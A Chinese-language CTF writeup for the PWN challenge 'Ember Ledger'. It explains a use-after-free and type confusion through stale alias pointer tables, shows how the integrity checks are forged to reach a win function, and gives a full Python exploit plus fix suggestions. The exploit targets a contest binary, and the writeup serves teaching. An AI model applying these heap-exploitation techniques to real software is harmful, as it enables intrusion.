# 余烬账簿 (Ember Ledger) Writeup

- 方向：PWN
- 分值：200PT
- 远程：`ncat --ssl pwn-81d78ffa79.ccb.xctf.org.cn 9999`
- 附件：`ledger`、`libc.so.6`、`ld-linux-x86-64.so.2`

---

## 1. 程序保护与基本信息

```text
Arch:      amd64-64-little
RELRO:     Full RELRO
Stack:     Canary found
NX:        NX enabled
PIE:       PIE enabled
```

- 程序被 strip，但 rodata 中保留了完整菜单和提示字符串，所以可以很快通过字符串交叉引用定位 `main`。
- 关键函数偏移：
  - `main`：`0x1f3c`
  - 普通结算回调 `callback`：`0x1cf0`（输出 `settled %llu credits`）
  - 真正的 `win` 函数：`0x1d16`（读取 `/home/ctf/flag`、`/flag`、`flag` 并输出）
  - keyed hash：`0x1a9f`
  - 混合函数：`0x19fc`
  - splitmix 终混函数：`0x1349`
- 程序有 20 个正常菜单项，实际跳转表里还有 21~25 五个隐藏的诊断项。诊断功能是初始化测试、malloc/free 演示、固定哈希输出等干扰项，不是本题主逻辑。

## 2. 目录与菜单逻辑

菜单：

```text
1 add  2 rollback  3 inspect  4 audit-word  5 audit-patch  6 settle
7 journal-open  8 journal-append  9 journal-read  10 journal-seal
11 checkpoint-open  12 checkpoint-rollback  13 checkpoint-word  14 checkpoint-patch  15 checkpoint-seal
16 token-open  17 token-rollback  18 token-word  19 token-patch
20 diagnostics  0 quit
```

### 2.1 三个对象池与两套指针表

程序在 BSS 里自建了三个对象池，每个对象 0x40 字节：

| 对象类型         | 对象区域  | 对象数量 | 当前指针表 | 残留别名表 |
| ---------------- | --------- | -------- | ---------- | ---------- |
| record / journal | `0x10800` | 64       | `0xc340`   | `0xc2c0`   |
| checkpoint       | `0x10400` | 16       | `0xc2a0`   | `0xc280`   |
| token            | `0x10000` | 16       | `0xc260`   | `0xc240`   |

三个 pool 都是简单的位图 + 空闲栈分配器：

- 分配时会从空闲栈顶取出一个未使用的 slot，清零后返回。
- 释放时清除位图，并把 slot 压回空闲栈顶。
- **释放函数只清空当前指针表，没有清空残留别名表。**

例如 record 的流程：

```c
// add
record_cur[id]  = obj;     // 0xc340
record_alias[id]= obj;     // 0xc2c0

// rollback
free_record(record_cur[id]);
record_cur[id] = NULL;
// record_alias[id] 仍然指向已经释放的 obj
```

对 checkpoint 和 token 也是同样的结构。

### 2.2 UAF 检查逻辑

三个“word / patch”操作都只要求“残留别名存在、当前表为空”：

```text
audit-word   : record_alias[id] != 0 && record_cur[id] == 0
audit-patch  : record_alias[id] != 0 && record_cur[id] == 0
checkpoint-word  : checkpoint_alias[id] != 0 && checkpoint_cur[id] == 0
checkpoint-patch : checkpoint_alias[id] != 0 && checkpoint_cur[id] == 0
token-word   : token_alias[id] != 0 && token_cur[id] == 0
token-patch  : token_alias[id] != 0 && token_cur[id] == 0
```

而 `journal-open` 会从三个 pool 中分别申请：

1. record pool 的一个 chunk → 全局活跃 journal（`0xc230`）
2. token pool 的一个 chunk → 全局活跃 token（`0xc220`）
3. checkpoint pool 的一个 chunk → 全局活跃 checkpoint（`0xc228`）

因此只要先制造并释放 slot 0，`journal-open` 就会把 journal 放进 freed record 的同一个 slot，而旧的 `record_alias[0]` 仍然指向它。这样后续的 `audit-patch` 就能直接改写活跃 journal 对象。

## 3. 漏洞与利用思路

### 3.1 核心 UAF / 类型混淆

程序没有对“残留别名指向的对象类型”做校验。利用顺序如下：

1. **record slot 0**：`add 0` → `rollback 0`，释放 slot 0，但 `0xc2c0[0]` 仍然指向它。
2. **token slot 0**：`token-open 0` → `token-rollback 0`，释放 slot 0，但 `0xc240[0]` 指向它。
3. **checkpoint slot 0/1/2**：`checkpoint-open 0/1/2` → 依次 rollback 0、1、2。空闲栈后进先出，最后释放的 slot 2 位于栈顶。
4. `journal-open`：
   - 活跃 journal 复用 record slot 0；
   - 活跃 token 复用 token slot 0；
   - 活跃 checkpoint 复用 checkpoint slot 2。
5. 此后：
   - `audit-patch id=0` 可以读写活跃 journal；
   - `token-word / token-patch id=0` 可以读写活跃 token；
   - `checkpoint-patch id=2` 可以读写活跃 checkpoint；
   - `checkpoint-word id=0/1` 仍然读取两个已经释放的 checkpoint（我们提前写入的值）。

### 3.2 篡改 journal / checkpoint 容量

`journal-append` 的边界检查按以下方式计算：

```text
capacity = min(journal->capacity, 0x2000)
if (offset + length <= capacity) memcpy(d000 + offset, ...)
```

初始 `journal->capacity = 0x800`，但对象本身是 64 字节，容量字段在偏移 `0x20`：

```text
journal+0x00 : magic
journal+0x08 : max_used
journal+0x10 : version (=1)
journal+0x20 : capacity
journal+0x28 : seal
```

因为 `audit-patch` 是按任意字节偏移写入，我们可以执行：

```text
audit-patch id=0 offset=0x20 length=8 data=0x2000
```

把活跃 journal 的容量从 `0x800` 改为 `0x2000`。

同时，`journal-read / journal-append` 开头会调用一个完整性检查（偏移 `0x1c1d`），其检查包括：

- journal magic、version
- checkpoint / token magic
- `checkpoint+0x10 == journal+0x28`
- `checkpoint+0x28 == journal+0x20`
- `checkpoint+0x08 == hash(checkpoint + checkpoint+0x10)`
- `journal+0x28 == hash(journal 的地址、journal+0x10、checkpoint 指针、c3f0)`

注意：**journal 的完整性哈希没有把 journal+0x20（容量）算进去，checkpoint 的校验和也没有把 checkpoint+0x28 算进去。** 因此我们只需用残留别名把两者的容量字段同时改成 0x2000，原有 seal 仍然有效。

```text
audit-patch      id=0 offset=0x20 == 0x2000   # journal.capacity
checkpoint-patch id=2 offset=0x28 == 0x2000   # checkpoint.capacity_mirror
```

这样 journal 操作就能覆盖 `0xd000` 到 `0xefff`，其中 `0xd800` 开始正好是 settle 所需的一组全局完整性字段。

### 3.3 完成 checkpoint / journal seal

程序中有三个全局状态：

- `c3c8`：checkpoint 阶段（0 → 1 → 2）
- `c3c4`：checkpoint 是否已 seal
- `c3c0`：journal 是否已 seal
- `c3e0`：checkpoint seal 的结果
- `c3e8`：journal seal 的结果

执行：

```text
checkpoint-word 0   # 读取 freed checkpoint[0] 的首个 qword（值为 1）
                    # c3d0 = 1, c3c8 = 1
checkpoint-word 1   # 读取 freed checkpoint[1] 的首个 qword（值为 2）
                    # c3d8 = 2, c3c8 = 2
checkpoint-seal     # c3e0 = hash(rol(c3d8, 23) ^ c3d0 ^ const, "ES_TPKHC")
                    # c3c4 = 1, d8c0 = c3e0
```

随后通过扩展后的 journal 读取 `d8c0`，得到 `C3E0`：

```text
journal-read 0x8c0  ->  journal[8c0] = c3e0
journal-append 0 8 <c3e0 小端>   # 写 d000
journal-seal                     # 计算 c3e8，c3c0=1，token[0]=c3e8，token+0x20=1
```

之后通过残留 token 别名读取活跃 token：

```text
token-word id=0 offset=0x00  ->  c3e8（journal seal）
token-word id=0 offset=0x10  ->  &d000（PIE 泄漏）
```

于是我们同时拿到 `c3e8`（记作 J）和运行时 `&d000`（记作 P）。

### 3.4 settle 的完整性检查与伪造

`settle` 通过前置状态检查后，会做一长串完整性判断，然后才会调用 `win`。令：

```text
P    = &d000（从 token+0x10 泄漏）
D800 = P + 0x800
D880 = D800 + 0x80
J    = c3e8
C    = c3e0
v    = J ^ C
```

它要求如下字段满足关系（`d808` 可以自由选择，这里取 0）：

```text
d800 = 0x6c65646765722d31              # "1-regdel"
d808 = 0
d810 = d808 ^ 0xc9c0b7a4fb455488
d818 = J
d820 = C
d840 = v ^ 0x517cc1b727220a95
d848 = splitmix(v ^ 0x7543ab3fa2810246)

d880 = J ^ D880 ^ 0x6a09e667f3bcc909
d888 = rol(d880, 29) + 0x2545f4914f6cdd1d

Ha = mix19fc(v, D800, X ^ 0x243f6a8885a308d3)
Hb = mix19fc(Ha ^ D880, C, (D800 >> 4) ^ 0x13198a2e03707344)
Hc = mix19fc(Ha ^ Hb, J ^ X, (D880 >> 3) ^ 0xa4093822299f31d0)
d890 = Hb
d898 = Hc
```

其中 `X` 是最终 record 的 `amount`，它还必须满足：

```text
(D800 >> 12) ^ X ^ 0x9e3779b97f4a7c15 == d808 (=0)
因此 X = (D800 >> 12) ^ 0x9e3779b97f4a7c15
```

同时对活跃 token 的要求：

```text
token+0x00 = J
token+0x08 = 0x544f4b454e5f5634        # magic
token+0x10 = &d000
token+0x18 = splitmix(v ^ P ^ 0x3c6ef372fe94f82b)
token+0x20 = 1
```

用残留 token 别名把 `token+0x18` 改成上面计算出的值，再添加 amount 为 X 的 record id=1，最后通过 journal-append 把伪造好的 d800~d89f 写入，执行 `settle 1`，完整性链全部通过，程序调用真正的 `win` 函数输出 flag。

> 说明：程序里 `mix19fc` 是偏移 `0x19fc` 的 4096 轮混合函数；`splitmix` 是偏移 `0x1349` 的函数。两者都是纯确定性运算，不依赖 libc，可以直接在 exp 中用 Python 复现。它们被 GDB 直接调用验证过。

## 4. 完整利用流程

1. `add 0 0x1111 <48个0>` → `rollback 0`；
2. `token-open 0` → `token-rollback 0`；
3. `checkpoint-open 0/1/2`，value 分别为 1、2、3，然后依次 rollback 0、1、2；
4. `journal-open`；
5. `audit-patch 0 0x20 8 0x2000`；
6. `checkpoint-patch 2 0x28 8 0x2000`；
7. `checkpoint-word 0`、`checkpoint-word 1`；
8. `checkpoint-seal`；
9. `journal-read 0x8c0` → 得到 C3E0；
10. `journal-append 0 8 <C3E0>` → `journal-seal`；
11. `token-word 0 0x00` → 得到 C3E8；`token-word 0 0x10` → 得到 &d000；
12. 计算 token+0x18，执行 `token-patch 0 0x18 8 <token18>`；
13. `add 1 <X> <48个0>`；
14. 计算 d800~d89f 的伪造块，分 4 次写入：
    - offset 0x800，长度 0x30
    - offset 0x830，长度 0x30
    - offset 0x860，长度 0x30
    - offset 0x890，长度 0x10
15. `settle 1` → 输出 flag。

## 5. 完整 EXP

```python
#!/usr/bin/env python3
# 余烬账簿 / Ember Ledger - exploit
import os, re, sys, time, ssl, socket, struct, subprocess, select

HOST = "xxxx"
PORT = 9999
M = (1 << 64) - 1


def rol(x, n):
    n %= 64
    return ((x << n) | (x >> (64 - n))) & M if n else (x & M)


def splitmix(x):
    x &= M
    x ^= x >> 30
    x = (x * 0xbf58476d1ce4e5b9) & M
    x ^= x >> 27
    x = (x * 0x94d049bb133111eb) & M
    x ^= x >> 31
    return x & M


def hash19fc(rdi, rsi, rdx):
    """Reimplementation of the binary's 4096-round mixing function."""
    rax = rsi & M
    r9 = rdx & M
    r8 = 0xd1b54a32d192ed03
    state = rdi & M
    for i in range(0x1000):
        t = rol((i ^ rax) & M, (i % 31) + 1)
        t = (t + r9 + state) & M
        t ^= t >> 27
        t = (t * 0x9e3779b185ebca87) & M
        t = rol(t, 17)
        state = ((rax + 0x94d049bb133111eb) & M) ^ t
        rax ^= (r8 + state) & M
        r8 = (r8 + 0x13198a2e03707344) & M
    return (rol(rax, 29) ^ state) & M


class BaseTube:
    def __init__(self):
        self.buf = b""

    def _recv(self, timeout):
        raise NotImplementedError

    def send(self, data):
        raise NotImplementedError

    def recvuntil(self, delim=b"> ", timeout=20):
        end = time.time() + timeout
        while delim not in self.buf:
            if time.time() > end:
                raise TimeoutError(self.buf)
            self.buf += self._recv(end - time.time())
        i = self.buf.index(delim) + len(delim)
        out, self.buf = self.buf[:i], self.buf[i:]
        return out


class ProcessTube(BaseTube):
    def __init__(self, argv, cwd):
        super().__init__()
        self.p = subprocess.Popen(argv, cwd=cwd, stdin=subprocess.PIPE,
                                  stdout=subprocess.PIPE,
                                  stderr=subprocess.STDOUT, bufsize=0)

    def _recv(self, timeout):
        r, _, _ = select.select([self.p.stdout], [], [], timeout)
        if not r:
            raise TimeoutError("process")
        data = os.read(self.p.stdout.fileno(), 4096)
        if not data:
            raise EOFError
        return data

    def send(self, data):
        self.p.stdin.write(data)
        self.p.stdin.flush()


class SocketTube(BaseTube):
    def __init__(self, host, port, use_ssl=True):
        super().__init__()
        sock = socket.create_connection((host, port), timeout=10)
        if use_ssl:
            ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        self.sock = sock

    def _recv(self, timeout):
        self.sock.settimeout(timeout)
        try:
            data = self.sock.recv(4096)
        except socket.timeout:
            raise TimeoutError("socket")
        if not data:
            raise EOFError
        return data

    def send(self, data):
        self.sock.sendall(data)


def q(x):
    return str(x).encode() + b"\n"


def le64(x):
    return struct.pack("<Q", x & M).hex().encode() + b"\n"


def parse_qword(out, pattern):
    m = re.search(pattern, out)
    if not m:
        raise RuntimeError("unexpected output: %r" % out)
    return int(m.group(1), 16)


def main():
    local = "--local" in sys.argv
    if local:
        tube = ProcessTube(["./ld-linux-x86-64.so.2", "--library-path", ".", "./ledger"],
                           "/tmp/ledger")
    else:
        tube = SocketTube(HOST, PORT, True)

    def op(n, args):
        tube.send(q(n) + b"".join(args))
        return tube.recvuntil(b"> ")

    tube.recvuntil(b"> ")

    # ---------- 1. Prepare UAF aliases, then open the journal ----------
    # record slot 0 -> freed -> reused as journal
    op(1, [q(0), q(0x1111), b"00" * 24 + b"\n"])
    op(2, [q(0)])
    # token slot 0 -> freed -> reused as the active journal token
    op(16, [q(0)])
    op(17, [q(0)])
    # checkpoint slots 0,1,2 -> freed; journal-open will reuse slot 2
    for i, val in enumerate((1, 2, 3)):
        op(11, [q(i), q(val), q(0)])
    for i in range(3):
        op(12, [q(i)])
    assert b"journal opened" in op(7, [])

    # ---------- 2. Type confusion: raise journal & checkpoint capacities ----------
    # stale record[0] now points at the live journal; +0x20 is its capacity
    assert b"audit patch recorded" in op(5, [q(0), q(0x20), q(8), le64(0x2000)])
    # stale checkpoint[2] now points at the live checkpoint; +0x28 mirrors capacity
    assert b"checkpoint patch recorded" in op(14, [q(2), q(0x28), q(8), le64(0x2000)])

    # ---------- 3. Drive checkpoint state to 2 and seal it ----------
    op(13, [q(0)])   # sets c3d0 = 1, c3c8 = 1
    op(13, [q(1)])   # sets c3d8 = 2, c3c8 = 2
    assert b"checkpoint sealed" in op(15, [])

    # ---------- 4. Leak C3E0 from d8c0 via the enlarged journal ----------
    out = op(9, [q(0x8c0)])
    C = parse_qword(out, rb"journal\[[0-9a-fA-F]+\]=([0-9a-fA-F]{16})")

    # ---------- 5. Put C3E0 at d000 and seal the journal ----------
    op(8, [q(0), q(8), le64(C)])
    assert b"journal sealed" in op(10, [])

    # ---------- 6. Leak C3E8 and &d000 through the stale active token ----------
    J = parse_qword(op(18, [q(0), q(0)]), rb"token\[0\] @00=([0-9a-fA-F]{16})")
    P = parse_qword(op(18, [q(0), q(0x10)]), rb"token\[0\] @10=([0-9a-fA-F]{16})")
    print("[+] C3E0 = %016x" % C)
    print("[+] C3E8 = %016x" % J)
    print("[+] &d000 = %016x" % P)

    D800 = P + 0x800
    D880 = D800 + 0x80
    v = J ^ C
    d808 = 0
    X = (D800 >> 12) ^ 0x9e3779b97f4a7c15 ^ d808
    d810 = d808 ^ 0xc9c0b7a4fb455488
    d840 = v ^ 0x517cc1b727220a95
    d848 = splitmix(v ^ 0x7543ab3fa2810246)
    d880 = J ^ D880 ^ 0x6a09e667f3bcc909
    d888 = (rol(d880, 29) + 0x2545f4914f6cdd1d) & M
    Ha = hash19fc(v, D800, X ^ 0x243f6a8885a308d3)
    Hb = hash19fc(Ha ^ D880, C, (D800 >> 4) ^ 0x13198a2e03707344)
    Hc = hash19fc(Ha ^ Hb, J ^ X, (D880 >> 3) ^ 0xa4093822299f31d0)
    tok18 = splitmix(v ^ P ^ 0x3c6ef372fe94f82b)
    print("[+] required amount X = %016x" % X)

    # ---------- 7. Patch token+0x18, create the final record ----------
    assert b"token patch recorded" in op(19, [q(0), q(0x18), q(8), le64(tok18)])
    assert b"record added" in op(1, [q(1), q(X), b"00" * 24 + b"\n"])

    # ---------- 8. Forge the d800..d89f integrity block via journal writes ----------
    block = bytearray(0xa0)
    fields = {0x00: 0x6c65646765722d31, 0x08: d808, 0x10: d810,
              0x18: J, 0x20: C, 0x40: d840, 0x48: d848,
              0x80: d880, 0x88: d888, 0x90: Hb, 0x98: Hc}
    for off, val in fields.items():
        struct.pack_into("<Q", block, off, val & M)
    for start, end in ((0x00, 0x30), (0x30, 0x60), (0x60, 0x90), (0x90, 0xa0)):
        chunk = bytes(block[start:end])
        assert b"journal updated" in op(8, [q(0x800 + start), q(len(chunk)),
                                            chunk.hex().encode() + b"\n"])

    # ---------- 9. Trigger settle; all checks pass and win() prints the flag ----------
    out = op(6, [q(1)])
    text = out.decode("latin1", "replace")
    print(text)
    m = re.search(r"flag\{[^}]+\}", text)
    if m:
        print("[+] FLAG: " + m.group(0))
    else:
        print("[-] flag not found")


if __name__ == "__main__":
    main()
```

运行方式：

```bash
python3 exp.py          # 远程 SSL
python3 exp.py --local  # 本地测试（需把题目文件放到 /tmp/ledger 并执行 ld 加载）
```

## 6. 修复建议

- `rollback` 时同时清空当前表和别名表，避免 stale pointer 被永久保留。
- `audit-word / audit-patch` 等操作除了检查指针非空，还应检查对象 magic 与对象池归属，防止跨对象类型混淆。
- journal 的容量字段和 checkpoint 的镜像容量应纳入完整性校验；或者容量在 seal 后禁止修改。
- `journal-append / journal-read` 应禁止对 seal 完成后的 journal 进行写入（目前只检查完整性，不检查 `c3c0`）。
- 将全局完整性块的写入范围严格限制在 journal 有效数据区内，避免数据区与安全元数据重叠。

## 7. Flag

```text
flag{xxxx5}
```
